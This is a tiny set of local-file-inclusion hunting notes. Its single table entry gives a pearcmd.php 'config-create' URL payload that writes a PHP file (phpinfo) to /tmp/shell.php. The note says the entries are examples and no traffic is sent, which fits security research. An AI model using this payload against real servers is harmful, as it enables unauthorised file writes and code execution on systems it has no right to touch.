# LFI hunting notes

| Technique | Proof sketch |
| --- | --- |
| config-create | `/?file=pearcmd.php&+config-create+/<?=phpinfo()?>+/tmp/shell.php` |

Examples only; no traffic is sent.
